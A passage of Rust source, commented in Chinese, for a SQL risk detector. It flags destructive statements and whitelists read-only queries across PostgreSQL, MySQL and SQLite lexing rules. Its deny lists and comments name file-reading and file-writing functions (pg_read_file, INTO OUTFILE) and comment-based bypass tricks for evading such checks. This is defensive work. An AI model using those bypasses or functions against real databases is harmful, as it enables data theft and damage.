//! 破坏性语句识别:执行前审查的检测层(纯函数,UI 无关)。
//!
//! `Danger` = 不可逆的数据/结构毁灭(DROP、TRUNCATE、无 WHERE 的 DELETE/UPDATE);
//! `Warning` = 结构性变更但通常可控(ALTER … DROP/RENAME、DROP INDEX 等)。

use regex::Regex;
use rust_i18n::t;
use std::collections::{BTreeMap, HashSet};
use std::sync::LazyLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RiskLevel {
    Danger,
    Warning,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RiskFinding {
    /// 语句原文(trim 后),审查弹窗里展示
    pub sql: String,
    pub level: RiskLevel,
    /// 操作类型标签,如 "DROP TABLE"、"DELETE 无 WHERE"
    pub kind: String,
    /// 受影响对象名(取最后一段、已去引号);解析不出时为 None
    pub object: Option<String>,
}

/// 词法规则。三种数据库对字符串、注释的解析不同(反斜杠转义、`#` 注释、`$$` 字符串、
/// 可执行注释……),只按一种规则分析会被另一种的写法绕过:分析器以为在字符串/注释里,
/// 数据库却当代码执行。所以每种规则都完整分析一遍,结果取并集。
#[derive(Clone, Copy, PartialEq, Eq)]
enum Rules {
    /// 单引号 '' 转义,E'' 字符串支持反斜杠,`$tag$` 字符串,`--` 注释
    Pg,
    /// 单/双引号均为字符串且支持反斜杠转义,`#` 与 `-- `(后跟空白)为注释,`/*! */` 内容会执行
    MySql,
    /// 单引号 '' 转义,`--` 注释,`[...]` 也是标识符引号
    Sqlite,
    /// PG 关闭 standard_conforming_strings 时:普通字符串里的反斜杠也是转义
    PgLegacy,
}

const ALL_RULES: [Rules; 4] = [Rules::Pg, Rules::MySql, Rules::Sqlite, Rules::PgLegacy];

/// 一条语句:原文范围 + 去掉字符串内容与注释后的文本(供关键字匹配)。
struct Lexed {
    range: std::ops::Range<usize>,
    clean: String,
}

fn is_ident_char(c: char) -> bool {
    c.is_alphanumeric() || c == '_'
}

/// 按给定规则把整段 SQL 切成语句(只在顶层 `;` 处切),同时生成去噪文本。
fn lex(doc: &str, rules: Rules) -> Vec<Lexed> {
    let chars: Vec<(usize, char)> = doc.char_indices().collect();
    let at = |k: usize| chars.get(k).map(|&(_, c)| c);
    let mut out = Vec::new();
    let mut clean = String::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut in_exec_comment = false;
    while i < chars.len() {
        let (pos, ch) = chars[i];
        let prev = if i > 0 { at(i - 1) } else { None };
        match ch {
            ';' => {
                out.push(Lexed {
                    range: start..pos,
                    clean: std::mem::take(&mut clean),
                });
                start = pos + 1;
                i += 1;
            }
            '\'' | '"' if ch == '\'' || rules == Rules::MySql => {
                // 字符串:内容丢弃。MySQL 与 PG 的 E'' 支持反斜杠转义
                let backslash = rules == Rules::MySql
                    || rules == Rules::PgLegacy
                    || (ch == '\''
                        && matches!(prev, Some('e' | 'E'))
                        && !(i >= 2 && at(i - 2).is_some_and(is_ident_char)));
                i += 1;
                while i < chars.len() {
                    let c = chars[i].1;
                    if backslash && c == '\\' {
                        i += 2;
                        continue;
                    }
                    if c == ch {
                        if at(i + 1) == Some(ch) {
                            i += 2;
                            continue;
                        }
                        i += 1;
                        break;
                    }
                    i += 1;
                }
                clean.push(' ');
            }
            '[' if rules == Rules::Sqlite => {
                // SQLite 的 [标识符]:到 ] 为止,内部的引号和 ; 都不算
                while i < chars.len() {
                    let c = chars[i].1;
                    clean.push(c);
                    i += 1;
                    if c == ']' {
                        break;
                    }
                }
            }
            '"' | '`' => {
                // 带引号的标识符:保留原文(对象名展示要用),内部的 ; 不切分
                clean.push(ch);
                i += 1;
                while i < chars.len() {
                    let c = chars[i].1;
                    clean.push(c);
                    i += 1;
                    if c == ch {
                        if at(i) == Some(ch) {
                            clean.push(ch);
                            i += 1;
                            continue;
                        }
                        break;
                    }
                }
            }
            '-' if at(i + 1) == Some('-')
                && (rules != Rules::MySql
                    || at(i + 2).is_none_or(|c| c.is_whitespace() || c.is_control())) =>
            {
                while i < chars.len() && chars[i].1 != '\n' {
                    i += 1;
                }
                clean.push(' ');
            }
            '#' if rules == Rules::MySql => {
                while i < chars.len() && chars[i].1 != '\n' {
                    i += 1;
                }
                clean.push(' ');
            }
            '*' if in_exec_comment && at(i + 1) == Some('/') => {
                in_exec_comment = false;
                i += 2;
                clean.push(' ');
            }
            '/' if at(i + 1) == Some('*') => {
                // 可执行注释:MySQL 的 `/*!`、MariaDB 的 `/*M!`,跳过标记与版本号,内容照常分析
                let mariadb = at(i + 2) == Some('M') && at(i + 3) == Some('!');
                if rules == Rules::MySql && (at(i + 2) == Some('!') || mariadb) {
                    i += if mariadb { 4 } else { 3 };
                    while at(i).is_some_and(|c| c.is_ascii_digit()) {
                        i += 1;
                    }
                    in_exec_comment = true;
                } else {
                    // 只有 PG 的块注释能嵌套;另两种遇到第一个 */ 就结束
                    let nested = matches!(rules, Rules::Pg | Rules::PgLegacy);
                    let mut depth = 1;
                    i += 2;
                    while i < chars.len() && depth > 0 {
                        match (chars[i].1, at(i + 1)) {
                            ('*', Some('/')) => {
                                depth -= 1;
                                i += 2;
                            }
                            ('/', Some('*')) if nested => {
                                depth += 1;
                                i += 2;
                            }
                            _ => i += 1,
                        }
                    }
                }
                clean.push(' ');
            }
            '$' if matches!(rules, Rules::Pg | Rules::PgLegacy)
                && !prev.is_some_and(is_ident_char) =>
            {
                // PG 美元引号 $tag$ … $tag$
                let mut k = i + 1;
                while at(k).is_some_and(is_ident_char) {
                    k += 1;
                }
                let tag_ok = at(k) == Some('$') && !at(i + 1).is_some_and(|c| c.is_ascii_digit());
                if tag_ok {
                    let tag: String = chars[i..=k].iter().map(|&(_, c)| c).collect();
                    let body_from = chars.get(k + 1).map_or(doc.len(), |&(p, _)| p);
                    match doc[body_from..].find(&tag) {
                        Some(off) => {
                            let end = body_from + off + tag.len();
                            while i < chars.len() && chars[i].0 < end {
                                i += 1;
                            }
                        }
                        None => i = chars.len(),
                    }
                    clean.push(' ');
                } else {
                    clean.push(ch);
                    i += 1;
                }
            }
            _ => {
                clean.push(ch);
                i += 1;
            }
        }
    }
    if start < doc.len() || !clean.trim().is_empty() {
        out.push(Lexed {
            range: start..doc.len(),
            clean,
        });
    }
    out
}

/// 按连接所用数据库的词法切分,供实际执行用:返回 (原文范围, 是否为空或只有注释)。
/// 建函数 / 存储过程 / 触发器的 `BEGIN … END` 主体不拆开;风险检查不做这层合并(宁可多看一眼里面的语句)。
pub(crate) fn split(doc: &str, dialect: super::Dialect) -> Vec<(std::ops::Range<usize>, bool)> {
    use super::Dialect;
    let rules = match dialect {
        Dialect::Pg => Rules::Pg,
        Dialect::Mysql => Rules::MySql,
        Dialect::Sqlite => Rules::Sqlite,
    };
    let mut out: Vec<(std::ops::Range<usize>, bool)> = Vec::new();
    // 正在拼的例程主体:还差几个 END
    let mut open = 0i32;
    for l in lex(doc, rules) {
        let inside = open > 0;
        let bare = QUOTED_IDENT.replace_all(&l.clean, " _ ");
        if inside || ROUTINE.is_match(&bare) {
            open = (open + block_balance(&bare, dialect, inside)).max(0);
        }
        match out.last_mut() {
            Some((r, blank)) if inside => {
                r.end = l.range.end;
                *blank = false;
            }
            _ => out.push((l.range, l.clean.trim().is_empty())),
        }
    }
    out
}

static ROUTINE: LazyLock<Regex> =
    LazyLock::new(|| {
        re(concat!(
            r"(?i)^\s*create\s+(?:or\s+replace\s+)?(?:definer\s*=[^(;]*?(?:\(\s*\))?[^(;]*?\s)?",
            r"(?:(?:temp|temporary|aggregate|constraint)\s+)*(?:function|procedure|trigger|event)\b"
        ))
    });
/// 带引号的标识符(叫 begin / end 的列不是块的开头结尾)。
static QUOTED_IDENT: LazyLock<Regex> = LazyLock::new(|| re(r#""[^"]*"|`[^`]*`|\[[^\]]*\]"#));
static BLOCK_WORD: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)(?:^|[^\w.$@])(begin\s+atomic|begin|case|end\s+(?:if|loop|while|repeat|case)|end)\b")
});

/// 一段例程主体里开了几个块、关了几个块(`BEGIN` / `CASE` 开,`END` 关;`END IF` 之类不算)。
/// PG 只有 `BEGIN ATOMIC` 的主体不在字符串里,别的 `BEGIN` 不当成块。
fn block_balance(clean: &str, dialect: super::Dialect, inside: bool) -> i32 {
    let mut n = 0;
    for c in BLOCK_WORD.captures_iter(clean) {
        let word = c[1].to_ascii_lowercase();
        n += match word.split_whitespace().collect::<Vec<_>>()[..] {
            ["begin", "atomic"] => 1,
            ["begin"] if dialect == super::Dialect::Pg => 0,
            ["begin"] => 1,
            // CASE 只在主体里成对数:主体之前(参数默认值等)出现的不影响
            ["case"] if inside || n > 0 => 1,
            ["end", "case"] | ["end"] if inside || n > 0 => -1,
            _ => 0,
        };
    }
    n
}

static SEGMENT: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"^(?:`([^`]+)`|"([^"]+)"|([\w$]+))"#).unwrap());

/// 从 `text` 开头读一个(可能带库名前缀的)标识符,返回最后一段的去引号形式。
fn read_object_name(text: &str) -> Option<String> {
    let mut s = text.trim_start();
    let mut last = None;
    while let Some(caps) = SEGMENT.captures(s) {
        let seg = caps
            .get(1)
            .or(caps.get(2))
            .or(caps.get(3))
            .unwrap()
            .as_str();
        last = Some(seg.to_string());
        s = &s[caps.get(0).unwrap().end()..];
        match s.strip_prefix('.') {
            Some(rest) => s = rest,
            None => break,
        }
    }
    last
}

fn object_after(text: &str, re: &Regex) -> Option<String> {
    re.find(text)
        .and_then(|m| read_object_name(&text[m.end()..]))
}

fn re(pattern: &str) -> Regex {
    Regex::new(pattern).unwrap()
}

static DROP_WHAT: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r"(?i)^drop\s+(?:materialized\s+)?(table|database|schema|view|index|trigger|sequence|function|procedure|type)\b",
    )
});
static DROP_ANY: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^drop\b"));
static TRUNCATE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^truncate\b"));
static TRUNCATE_OBJ: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)^truncate\s+(?:table\s+)?(?:only\s+)?(?:if\s+exists\s+)?"));
static DELETE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^delete\b"));
static UPDATE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^update\b"));
static WHERE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)\bwhere\b"));
static DELETE_OBJ: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)^delete\s+(?:low_priority\s+|quick\s+|ignore\s+)*from\s+(?:only\s+)?")
});
static UPDATE_OBJ: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)^update\s+(?:only\s+|low_priority\s+|ignore\s+)*"));
static ALTER_TABLE: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)^alter\s+table\s+(?:if\s+exists\s+)?(?:only\s+)?"));
static DROP_WORD: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)\bdrop\b"));
static RENAME_WORD: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)\brename\b"));
static WITH: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^with\b"));
static EXPLAIN_ANALYZE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^explain\b[^;]*\banalyze\b"));
static DML_WORD: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)\b(insert|update|delete|merge)\b"));
static PROCEDURAL: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^(do|call|exec|execute)\b"));

/// 分析单条语句(已去噪),命中返回 (level, kind, object)。
fn classify(clean: &str) -> Option<(RiskLevel, String, Option<String>)> {
    let s = clean.trim();
    if s.is_empty() {
        return None;
    }
    if let Some(caps) = DROP_WHAT.captures(s) {
        let what_raw = caps.get(1).unwrap().as_str();
        let what = what_raw.to_ascii_uppercase();
        let danger = matches!(what.as_str(), "TABLE" | "DATABASE" | "SCHEMA" | "VIEW");
        let obj_re = re(&format!(
            r"(?i)^drop\s+(?:materialized\s+)?{what_raw}\s+(?:if\s+exists\s+)?(?:concurrently\s+)?"
        ));
        let level = if danger {
            RiskLevel::Danger
        } else {
            RiskLevel::Warning
        };
        return Some((level, format!("DROP {what}"), object_after(s, &obj_re)));
    }
    if DROP_ANY.is_match(s) {
        return Some((RiskLevel::Warning, "DROP".into(), None));
    }
    if TRUNCATE.is_match(s) {
        return Some((
            RiskLevel::Danger,
            "TRUNCATE".into(),
            object_after(s, &TRUNCATE_OBJ),
        ));
    }
    // WHERE 只认顶层的:`UPDATE t SET a = (SELECT 1 WHERE true)` 的 WHERE 在子查询里,整表照样被改
    let top = top_level(s);
    if DELETE.is_match(s) && !WHERE.is_match(&top) {
        return Some((
            RiskLevel::Danger,
            t!("core.risk.delete_no_where").to_string(),
            object_after(s, &DELETE_OBJ),
        ));
    }
    if UPDATE.is_match(s) && !WHERE.is_match(&top) {
        return Some((
            RiskLevel::Danger,
            t!("core.risk.update_no_where").to_string(),
            object_after(s, &UPDATE_OBJ),
        ));
    }
    // PG 数据修改 CTE:`WITH x AS (DELETE …) SELECT …` 开头不是 DELETE 也会改数据
    if WITH.is_match(s) && DML_WORD.is_match(s) {
        return Some((
            RiskLevel::Warning,
            t!("core.risk.with_dml").to_string(),
            None,
        ));
    }
    // EXPLAIN ANALYZE 会真正执行被分析的语句
    if EXPLAIN_ANALYZE.is_match(s) && DML_WORD.is_match(s) {
        return Some((
            RiskLevel::Warning,
            t!("core.risk.explain_analyze_write").to_string(),
            None,
        ));
    }
    // 匿名块 / 存储过程:内部做什么无法静态判断
    if let Some(caps) = PROCEDURAL.captures(s) {
        return Some((
            RiskLevel::Warning,
            t!("core.risk.procedural", kind = caps[1].to_ascii_uppercase()).to_string(),
            None,
        ));
    }
    if let Some(m) = ALTER_TABLE.find(s) {
        let object = read_object_name(&s[m.end()..]);
        if DROP_WORD.is_match(s) {
            return Some((RiskLevel::Warning, "ALTER TABLE … DROP".into(), object));
        }
        if RENAME_WORD.is_match(s) {
            return Some((RiskLevel::Warning, "ALTER TABLE … RENAME".into(), object));
        }
    }
    None
}

/// 去掉括号里的内容(子查询、函数参数),只留顶层文本。
fn top_level(clean: &str) -> String {
    let mut depth = 0usize;
    let mut out = String::with_capacity(clean.len());
    for c in clean.chars() {
        match c {
            '(' => {
                depth += 1;
                out.push(' ');
            }
            ')' => depth = depth.saturating_sub(1),
            _ if depth == 0 => out.push(c),
            _ => {}
        }
    }
    out
}

/// 不改数据的会话语句(事务控制、保存点、切库),prod 上不单独确认(其中的写语句照常确认)。
static SESSION_HARMLESS: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)^(?:begin|start\s+transaction|commit|end|rollback|abort|savepoint|release|use)\b")
});
/// 读语句里能改数据的写法:数据修改 CTE、SELECT … INTO、FOR UPDATE / FOR SHARE 加锁。
/// 只列语句词,不含能当函数名、列名的词(replace、comment、set……),免得常用查询误弹窗。
static WRITE_IN_READ: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)\b(insert|update|delete|merge|upsert|into|for\s+(?:key\s+)?share)\b"));
static SHOW_HEAD: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^(show|desc|describe)\b"));

/// prod 兜底用的只读判断(一条已去掉字符串与注释的语句):读关键字开头、没有写法、PRAGMA 只读、
/// 只调用安全函数。防的是手误而不是刻意绕过,所以比 [`is_read_only`] 宽:允许注释、引号标识符。
fn looks_read(clean: &str) -> bool {
    let s = clean.trim_start_matches(|c: char| c == '(' || c.is_whitespace());
    // EXPLAIN ANALYZE / MySQL 的 DESC ANALYZE 会真正执行里面的语句(建表、EXECUTE 预备语句……):
    // 按完整的写关键字表判断
    static ANALYZE_RUN: LazyLock<Regex> =
        LazyLock::new(|| re(r"(?is)^(explain|desc|describe)\b.*\banaly[sz]e\b"));
    if ANALYZE_RUN.is_match(s) {
        return !WRITE_WORD.is_match(s) && calls_only_safe_functions(s);
    }
    if SHOW_HEAD.is_match(s) {
        return true;
    }
    let is_pragma = s.to_ascii_lowercase().starts_with("pragma");
    READ_HEAD.is_match(s)
        && !WRITE_IN_READ.is_match(s)
        && pragma_is_read(s)
        && (is_pragma || calls_only_safe_functions(s))
}

/// prod 连接的兜底:黑名单没命中、又不能判定为只读的语句(MERGE、COPY、REPLACE、INSERT、
/// 调用有副作用函数的 SELECT……)一律要确认。放行只认白名单,不再靠黑名单列举写法。
fn classify_not_read(clean: &str) -> Option<(RiskLevel, String, Option<String>)> {
    let s = clean.trim();
    // 会话语句里夹带写入的不算(MariaDB 的 BEGIN NOT ATOMIC … END、PG 的 COMMIT PREPARED 提交两阶段事务)
    static SESSION_WRITE: LazyLock<Regex> =
        LazyLock::new(|| re(r"(?i)\b(prepared|not\s+atomic|insert|update|delete|merge|into)\b"));
    let harmless = SESSION_HARMLESS.is_match(s) && !SESSION_WRITE.is_match(s);
    if s.is_empty() || harmless || looks_read(s) {
        return None;
    }
    let head = s
        .split(|c: char| !is_ident_char(c))
        .find(|w| !w.is_empty())
        .unwrap_or("SQL")
        .to_ascii_uppercase();
    Some((RiskLevel::Warning, t!("core.risk.prod_statement", kind = head).to_string(), None))
}

/// 带 WHERE 的 UPDATE / DELETE(严格模式才算命中:prod 上执行前也要确认并预估影响范围)。
fn classify_guarded_write(clean: &str) -> Option<(RiskLevel, String, Option<String>)> {
    let s = clean.trim();
    if DELETE.is_match(s) {
        return Some((RiskLevel::Warning, t!("core.risk.delete_where").to_string(), object_after(s, &DELETE_OBJ)));
    }
    if UPDATE.is_match(s) {
        return Some((RiskLevel::Warning, t!("core.risk.update_where").to_string(), object_after(s, &UPDATE_OBJ)));
    }
    None
}

/// 分析一段 SQL(可多语句),返回全部破坏性命中(按出现顺序)。
/// 按三种数据库的词法规则各分析一遍取并集:任一规则下危险就提示。
pub fn analyze_sql(doc: &str) -> Vec<RiskFinding> {
    analyze_with(doc, false)
}

/// 同 [`analyze_sql`],另把带 WHERE 的 UPDATE / DELETE 也列为命中(prod 连接用)。
pub fn analyze_sql_strict(doc: &str) -> Vec<RiskFinding> {
    analyze_with(doc, true)
}

/// MySQL 连接上的风险检查结果:命中 + 是否要做改表结构评估。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MysqlFinding {
    pub finding: RiskFinding,
    /// 改表结构的语句(ALTER TABLE、CREATE / DROP INDEX … ON、OPTIMIZE TABLE):执行前评估锁表与重建风险
    pub schema_change: bool,
    /// 只因改表结构才列出(本身不算破坏性):非 prod 连接评估为高风险时才需要确认
    pub assess_only: bool,
}

/// 同 [`analyze_sql`] / [`analyze_sql_strict`],另把 MySQL 的改表结构语句也列出(做 Online DDL 风险评估)。
pub fn analyze_sql_mysql(doc: &str, strict: bool) -> Vec<MysqlFinding> {
    let mut found: Vec<(usize, MysqlFinding)> = analyze_positions(doc, strict, &[Rules::MySql])
        .into_iter()
        .map(|(at, f)| {
            let schema_change = super::alter::schema_change(&f.sql).is_some();
            (at, MysqlFinding { finding: f, schema_change, assess_only: false })
        })
        .collect();
    let mut seen: std::collections::HashSet<String> = found.iter().map(|(_, g)| g.finding.sql.clone()).collect();
    for l in lex(doc, Rules::MySql) {
        let raw = doc[l.range.clone()].trim();
        if raw.is_empty() || seen.contains(raw) {
            continue;
        }
        if let Some((kind, table)) = super::alter::schema_change(raw) {
            let finding = RiskFinding { sql: raw.to_string(), level: RiskLevel::Warning, kind: kind.into(), object: Some(table) };
            seen.insert(raw.to_string());
            found.push((l.range.start, MysqlFinding { finding, schema_change: true, assess_only: true }));
        }
    }
    found.sort_by_key(|(start, _)| *start);
    found.into_iter().map(|(_, f)| f).collect()
}

fn analyze_with(doc: &str, strict: bool) -> Vec<RiskFinding> {
    // PG 与 SQLite 连接共用:兜底按这两种词法切分
    analyze_positions(doc, strict, &[Rules::Pg, Rules::Sqlite]).into_iter().map(|(_, f)| f).collect()
}

/// 已列出的语句在原文里占的范围(起点 → 终点),互不相交:相交的合并成一段,查重叠只看一段。
#[derive(Default)]
struct Covered(BTreeMap<usize, usize>);

impl Covered {
    fn overlaps(&self, r: &std::ops::Range<usize>) -> bool {
        self.0.range(..r.end).next_back().is_some_and(|(_, &end)| r.start < end)
    }

    fn add(&mut self, r: std::ops::Range<usize>) {
        let (mut start, mut end) = (r.start, r.end);
        while let Some((&s, &e)) = self.0.range(..end).next_back().filter(|(_, &e)| start < e) {
            self.0.remove(&s);
            start = start.min(s);
            end = end.max(e);
        }
        self.0.insert(start, end);
    }
}

/// 全部命中及其在原文中的起始位置(已按位置排好)。
fn analyze_positions(doc: &str, strict: bool, fallback_rules: &[Rules]) -> Vec<(usize, RiskFinding)> {
    let mut found: Vec<(usize, RiskFinding)> = Vec::new();
    // 已列出的(语句, 类型)。用集合查重:导入上万条语句时逐条比对会按平方增长
    let mut seen: HashSet<(&str, String)> = HashSet::new();
    for rules in ALL_RULES {
        for l in lex(doc, rules) {
            let raw = doc[l.range.clone()].trim();
            if raw.is_empty() {
                continue;
            }
            let hit = classify(&l.clean).or_else(|| strict.then(|| classify_guarded_write(&l.clean)).flatten());
            if let Some((level, kind, object)) = hit {
                if seen.insert((raw, kind.clone())) {
                    found.push((l.range.start, RiskFinding { sql: raw.to_string(), level, kind, object }));
                }
            }
        }
    }
    // prod:其余不能判定为只读的语句也要确认。只按连接所用数据库的词法切分,
    // 别的词法切出的残片(MySQL 的 \' 、PG 的 $$ 函数体)不当成语句;整段只读就不必逐条看
    if strict && !is_single_read(doc) && !is_read_only(doc) {
        let mut covered = Covered::default();
        for (at, f) in &found {
            let from = at + doc[*at..].find(f.sql.as_str()).unwrap_or(0);
            covered.add(from..from + f.sql.len());
        }
        for &rules in fallback_rules {
            for l in lex(doc, rules) {
                let raw = doc[l.range.clone()].trim();
                if raw.is_empty() || covered.overlaps(&l.range) {
                    continue;
                }
                if let Some((level, kind, object)) = classify_not_read(&l.clean) {
                    covered.add(l.range.clone());
                    found.push((l.range.start, RiskFinding { sql: raw.to_string(), level, kind, object }));
                }
            }
        }
    }
    // 同一条语句在某种词法规则下已判为危险(如 WHERE 只出现在另一种规则的字符串里),
    // 就不再重复列出它的「带 WHERE」命中
    if strict {
        let guarded = [t!("core.risk.delete_where").to_string(), t!("core.risk.update_where").to_string()];
        let dangerous: HashSet<String> =
            found.iter().filter(|(_, f)| !guarded.contains(&f.kind)).map(|(_, f)| f.sql.clone()).collect();
        found.retain(|(_, f)| !guarded.contains(&f.kind) || !dangerous.contains(&f.sql));
    }
    found.sort_by_key(|(start, _)| *start);
    found
}

static READ_HEAD: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)^(select|show|explain|desc|describe|values|table|with|pragma)\b"));
static WRITE_WORD: LazyLock<Regex> = LazyLock::new(|| {
    re(concat!(
        r"(?i)\b(insert|update|delete|merge|replace|upsert|drop|alter|truncate|create|",
        r"rename|grant|revoke|call|do|exec|execute|copy|load|lock|unlock|vacuum|reindex|",
        r"cluster|refresh|comment|set|reset|into|outfile|dumpfile|nextval|setval|",
        r"pg_terminate_backend|pg_cancel_backend|lo_unlink|dblink_exec|sleep|pg_sleep|",
        // FOR SHARE / FOR KEY SHARE 加共享行锁(FOR UPDATE、LOCK IN SHARE MODE 已由 update、lock 挡住):
        // 只读会话不拦,MySQL 在用户事务里的保存点回滚也不释放,会一直挡住业务写入
        r"benchmark|kill|shutdown|flush|purge|handler|attach|detach|for\s+(?:key\s+)?share)\b"
    ))
});

/// 给「数据库强制只读的会话」用的单条读语句判断(MCP 的 run_query):在 [`is_read_only`] 之外,
/// 也放行带引号标识符(`"Orders"`、`` `order` ``)等写法的 SELECT。条件:三种词法规则下都只有一条语句、
/// 以读关键字开头(不含 PRAGMA)、原文里没有写入/副作用关键字、只调用安全函数;
/// 漏判的写入由只读会话拒绝,这里只挡只读会话管不到的副作用(sleep、INTO OUTFILE 等)。
pub fn is_single_read(doc: &str) -> bool {
    if is_read_only(doc) {
        return true;
    }
    if statement_count(doc) != Some(1) {
        return false;
    }
    // 注释能把函数名和括号隔开(`pg_sleep/**/(1)`),让函数白名单失效;MySQL 的 /*! */ 还会被执行
    if doc.contains("--") || doc.contains("/*") || doc.contains("*/") || doc.contains('#') {
        return false;
    }
    // 带引号的函数名("pg_read_file"(…))与 PG 的 U& 转义名字,白名单不逐个推敲,一律不收
    static QUOTED_CALL: LazyLock<Regex> = LazyLock::new(|| re(r#"(?i)["`\]]\s*\(|\bu&\s*["']"#));
    if QUOTED_CALL.is_match(doc) {
        return false;
    }
    let s = doc.trim().trim_matches(';').trim();
    READ_HEAD.is_match(s)
        && !s.to_ascii_lowercase().starts_with("pragma")
        && !WRITE_WORD.is_match(s)
        && calls_only_safe_functions(s)
}

/// 会改会话状态的语句(事务控制、SET / RESET、LOCK、USE、PRAGMA、会话级锁与变量、临时表等):
/// 在共享会话上执行后状态会一直留着,之后的语句会落进没提交的事务、带着改过的设置或一直持锁,
/// MCP 的 execute_sql 拒收。函数与变量按名字在全文里找(不要求紧跟括号:注释隔开也认得出)。
pub fn changes_session_state(stmt: &str) -> bool {
    static LEAD: LazyLock<Regex> =
        LazyLock::new(|| re(r"(?s)^(?:\s+|;|--[^\n]*(?:\n|$)|#[^\n]*(?:\n|$)|/\*.*?\*/|\()*"));
    static HEAD: LazyLock<Regex> = LazyLock::new(|| {
        re(concat!(
            r"(?i)^(begin|start|commit|end|rollback|abort|savepoint|release|set|reset|lock|unlock|",
            r"use|discard|listen|unlisten|prepare|deallocate|execute|declare|close|fetch|move|",
            r"pragma|attach|detach|handler|xa|load|flush|do|call)\b"
        ))
    });
    static ANYWHERE: LazyLock<Regex> = LazyLock::new(|| {
        re(concat!(
            r"(?i)\b(set_config|pg_advisory_lock\w*|pg_try_advisory_lock\w*|pg_advisory_xact_lock\w*|",
            r"get_lock|release_lock|release_all_locks|dblink\w*)\b|",
            r"\binto\s+@|:=|\binto\s+(?:global\s+|local\s+)?(?:temp|temporary|unlogged)\b|",
            r#"\bcreate\s+(?:or\s+replace\s+)?(?:global\s+|local\s+)?temp(?:orary)?\b|[\s.,("'`\[](?:pg_temp\w*|temp)["'`\]]?\s*\.|"#,
            // PG 的 U&"..." / U&'...' 能用转义拼出任意名字(U&"set\005fconfig"),一律不收
            r#"(?i)\bu&\s*["']"#
        ))
    });
    let rest = LEAD.find(stmt).map_or(stmt, |m| &stmt[m.end()..]);
    HEAD.is_match(rest) || ANYWHERE.is_match(stmt)
}

/// 是否能确定整段 SQL 都是只读语句。用于「免确认直接执行」的放行判断:
/// 黑名单(analyze_sql)漏判的写法很多,放行只认白名单——开头是只读语句,
/// 且全文(去掉字符串与注释后)不含任何写操作关键字;并且三种词法规则下都必须成立。
/// 宁可误判为非只读而多问一次。
pub fn is_read_only(doc: &str) -> bool {
    // 各数据库解析不一致的写法(反斜杠转义、# / -- / /* 注释、$$ 字符串、[ ] 与 " ` 引号标识符)
    // 是绕过检测的根源。免确认只给最朴素的语句:出现任何这类字符就要求确认,不再逐个推敲规则。
    // 单引号字符串仍然允许,但其中不能含上述字符(反斜杠会改变字符串在 MySQL 里的结束位置)。
    if has_dialect_sensitive_syntax(doc) {
        return false;
    }
    ALL_RULES.iter().all(|&rules| {
        let stmts: Vec<String> = lex(doc, rules)
            .into_iter()
            .map(|l| l.clean.trim().to_string())
            .filter(|s| !s.is_empty())
            .collect();
        !stmts.is_empty()
            && stmts.iter().all(|s| clean_is_read(s))
    })
}

/// 一条已去掉字符串与注释的语句看起来是否只读:读关键字开头、不含写入/副作用关键字、
/// PRAGMA 只读、只调用安全函数。
fn clean_is_read(s: &str) -> bool {
    let is_pragma = s.to_ascii_lowercase().starts_with("pragma");
    READ_HEAD.is_match(s)
        && !WRITE_WORD.is_match(s)
        && pragma_is_read(s)
        // PRAGMA 的括号是参数,已由 pragma_is_read 按白名单把关
        && (is_pragma || calls_only_safe_functions(s))
}

/// 按三种数据库的词法规则各切一遍语句:都切出同样条数时返回条数,否则 None。
/// 用于「只接受单条语句」的判断:各库对注释、引号、转义的解析不同,
/// 只要有一种规则下不是一条,就不能当作单条语句执行。
pub fn statement_count(doc: &str) -> Option<usize> {
    let mut counts = ALL_RULES
        .iter()
        .map(|&rules| lex(doc, rules).into_iter().filter(|l| !l.clean.trim().is_empty()).count());
    let first = counts.next()?;
    counts.all(|n| n == first).then_some(first)
}

/// 是否含有在不同数据库里解析结果可能不同的写法。
fn has_dialect_sensitive_syntax(doc: &str) -> bool {
    doc.contains(['\\', '#', '$', '[', ']', '"', '`'])
        || doc.contains("--")
        || doc.contains("/*")
        || doc.contains("*/")
}

/// PRAGMA 只放行读取类;`PRAGMA journal_mode(WAL)` 这类括号写法也会改设置,不能只看 `=`。
fn pragma_is_read(s: &str) -> bool {
    static PRAGMA: LazyLock<Regex> =
        LazyLock::new(|| re(r"(?is)^pragma\s+(?:[\w$]+\.)?([\w$]+)\s*(.*)$"));
    const READ_PRAGMAS: &[&str] = &[
        "table_info",
        "table_xinfo",
        "table_list",
        "index_list",
        "index_info",
        "index_xinfo",
        "foreign_key_list",
        "database_list",
        "collation_list",
        "function_list",
        "module_list",
        "pragma_list",
        "compile_options",
    ];
    match PRAGMA.captures(s) {
        Some(caps) => {
            READ_PRAGMAS.contains(&caps[1].to_ascii_lowercase().as_str()) && !caps[2].contains('=')
        }
        // 不是 PRAGMA 语句(或无法识别的 PRAGMA 写法)
        None => !s.to_ascii_lowercase().starts_with("pragma"),
    }
}

/// 函数调用也走白名单:SELECT 里调用的函数可能有副作用(set_config、pg_notify、
/// load_extension、GET_LOCK、用户自定义函数……),只放行常见的内置纯函数。
fn calls_only_safe_functions(s: &str) -> bool {
    // 函数名可以带 schema 前缀,也可以加引号("set_config" / `f`),都要识别出来
    static CALL: LazyLock<Regex> = LazyLock::new(|| {
        re(concat!(
